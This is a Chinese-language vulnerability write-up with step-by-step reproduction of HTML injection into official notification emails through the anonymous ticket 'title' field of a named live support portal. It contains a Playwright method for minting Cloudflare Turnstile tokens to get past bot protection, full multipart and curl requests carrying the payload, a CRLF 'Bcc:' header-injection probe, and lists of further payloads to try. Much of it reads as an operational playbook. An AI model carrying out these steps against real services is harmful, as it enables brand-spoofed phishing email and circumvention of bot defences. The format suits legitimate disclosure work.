# chat.zke.com 匿名工单 title → 官方通知邮件 HTML 输出编码缺失

## 0. 结论一句话

`POST /api/public/tickets`（multipart，匿名）的 `title` 被**原样**拼进官方通知邮件
「Ticket Submitted Successfully」的 HTML 正文与 Subject，未做 HTML 实体化。
因此可用官方发信域 `noreply@notice.<品牌域>` 向**任意**收件箱投递攻击者控制的 HTML
（版式伪造、内嵌标签/内联样式）；`description` 不进邮件正文，只有 `title` 是 sink。

- vuln_class: output encoding validation（邮件模板输出编码）
- 严重度: medium（内容注入/发信域信任滥用；外链 URL 已被服务端过滤，非浏览器 XSS）

## 1. 前置条件

1. 目标客服/工单门户可达（本例 `https://chat.zke.com`，NexusOps 风格前端）。
2. 能过 Cloudflare Turnstile：
   - `GET /api/public/config` → `{"captcha_type":"turnstile","turnstile_site_key":"0x4AAAAAADwGeEy_tEAn6ALq","under_attack_mode":true}`
   - 必须用 **headful Chromium（Xvfb）在目标源内** `turnstile.render(...)` 现铸；token 与 hostname/sitekey 绑定且一次性。
   - `challenges.cloudflare.com` 的流量要绕开记录代理直连，否则 widget WebSocket 被掐断、token 铸不出来。
3. 一个自控收件箱（一次性邮箱服务即可），且其域名不在目标黑名单内。
   - 黑名单现象：`This email domain is not supported`
   - 尾部点绕过在本接口会被拒：`Trailing dot in domain`
4. 提交时**不需要登录态**，也不需要 `pow_payload`（2026-11 窗口内实测）。

## 2. 复现步骤

### 2.1 侦察人机门

```bash
curl -sS --noproxy '*' https://chat.zke.com/api/public/config
# 200 {captcha_type:"turnstile", turnstile_site_key:"0x4AAAAAADwGeEy_tEAn6ALq", under_attack_mode:true}
```

### 2.2 现铸 Turnstile（Playwright headful）

```python
# Xvfb :99 & DISPLAY=:99
# page.goto("https://chat.zke.com/")
# page.evaluate("""() => {
#   const d=document.createElement('div'); document.body.appendChild(d);
#   turnstile.render(d, {sitekey:'0x4AAAAAADwGeEy_tEAn6ALq',
#     callback: t => { window.__t = t; }});
# }""")
# 轮询 window.__t
```

### 2.3 匿名建单（title 即 payload）

```http
POST /api/public/tickets HTTP/1.1
Host: chat.zke.com
Content-Type: multipart/form-data; boundary=----zk

------zk
Content-Disposition: form-data; name="main_type"

general
------zk
Content-Disposition: form-data; name="sub_type"

other
------zk
Content-Disposition: form-data; name="email"

<你的收件箱>@<一次性邮箱域>
------zk
Content-Disposition: form-data; name="title"

<a href="https://<你的canary域>/x">click9320</a>
------zk
Content-Disposition: form-data; name="description"

plain body <img src="https://<你的canary域>/p.png"><b>bold</b>
------zk
Content-Disposition: form-data; name="uid"

------zk
Content-Disposition: form-data; name="im"

------zk
Content-Disposition: form-data; name="language"

en_US
------zk
Content-Disposition: form-data; name="captcha_token"

<真 Turnstile>
------zk
Content-Disposition: form-data; name="fingerprint"

zk9320fp
------zk
Content-Disposition: form-data; name="_render_ts"

<epoch ms>
------zk--
```

```bash
curl -sS --noproxy '*' -X POST 'https://chat.zke.com/api/public/tickets' \
  -F 'main_type=general' -F 'sub_type=other' \
  -F 'email=<inbox>@<domain>' \
  -F 'title=<a href="https://<canary>/x">click9320</a>' \
  -F 'description=plain body' -F 'uid=' -F 'im=' -F 'language=en_US' \
  -F 'captcha_token=<real turnstile>' -F 'fingerprint=zk9320fp' \
  -F "_render_ts=$(date +%s%3N)"
```

期望：

```json
200 {"success":true,"ref_id":"T-<date>-<ref>","id":"<uuid>","token":null}
```

### 2.4 读邮件原文（不要读渲染后文本）

一次性邮箱 API 示例（tempmail.plus）：

```bash
curl -sS --noproxy '*' \
  'https://tempmail.plus/api/mails/<mailId>?email=<inbox>@<domain>&epin=<epin>'
```

也可用 IMAP / 自建 catch-all。等 10–30s 再轮询。

期望的原始邮件：

```
From: <品牌> <noreply@notice.<品牌域>>
Subject: [<品牌>] Ticket Submitted Successfully: <a href="[安全拦截：外部非受信链接已屏蔽，请使用窗口自带的图片上传功能]">click9320</a>

<p style="...">Subject:</p>
<p style="margin:4px 0 0 0; font-size:15px; color:#334155;">
  <a href="[安全拦截：外部非受信链接已屏蔽，请使用窗口自带的图片上传功能]">click9320</a>
</p>
```

## 3. 判据

| 判据 | 期望 | 说明 |
|---|---|---|
| 邮件 From | `noreply@notice.<品牌域>` | 官方发信域，非伪造 |
| Subject | 含逐字 `<a href=...>click</a>` | 未实体化 |
| body_html | `<a>` 为真实标签，无 `&lt;a&gt;` | 输出编码缺失成立 |
| description 对照 | 正文完全不含 description | 证明只有 title 是 sink |
| 头注入对照 | title 内 `\r\nBcc:` 压平成空格、Bcc 箱 count=0 | 头注入不可用（阴性，别误报） |
| 外链对照 | http(s) URL 被替换为「外部非受信链接已屏蔽…」 | 直接外链钓鱼被缓解 |

## 4. 可用的载荷面（受过滤器约束后的真实影响）

- 任意 HTML 标签、内联 `style`、表格布局 → **伪造官方邮件版式/文案**
- `href` 中的外部 URL 会被服务端链接过滤器替换成屏蔽提示 ⇒ 拿不到活外链
- 可试：无 `href` 的 `<a>`、`mailto:`、相对路径、`data:`、图片 `src`（观察是否同样被替换）
- 邮件客户端普遍不执行 JS ⇒ 不要按 XSS 打；影响是内容伪造 / 品牌信任滥用 / 收件人侧社工前置

## 5. 阴性结论（已实测排除，别再走）

1. `description` 不进邮件正文 —— 在 description 里塞 `<img onerror>`、`<b>` 均无效。
2. CRLF 头注入被压平 —— `title=zkeprobe\r\nBcc: b@domain` → Subject 显示为
   `...zkeprobe Bcc: b@domain`（空格），自控 B 收件箱无副本。
3. 外部 http(s) 链接被服务端替换为「外部非受信链接已屏蔽，请使用窗口自带的图片上传功能」。

## 6. 常见假阴性

- 用系统代理/TUN 打接口 → TLS EOF 或中间层 HTML，误判"接口不存在"。
- Turnstile 不在目标源内铸 / token 过期。
- 邮箱域被黑名单（`This email domain is not supported`）。
- 只看邮件客户端渲染结果就断言"没注入"（标签被渲染成元素，本就看不出尖括号）。
- 轮询太早（邮件有延迟），或把 `ref_id` 返回当成功而没去读原文。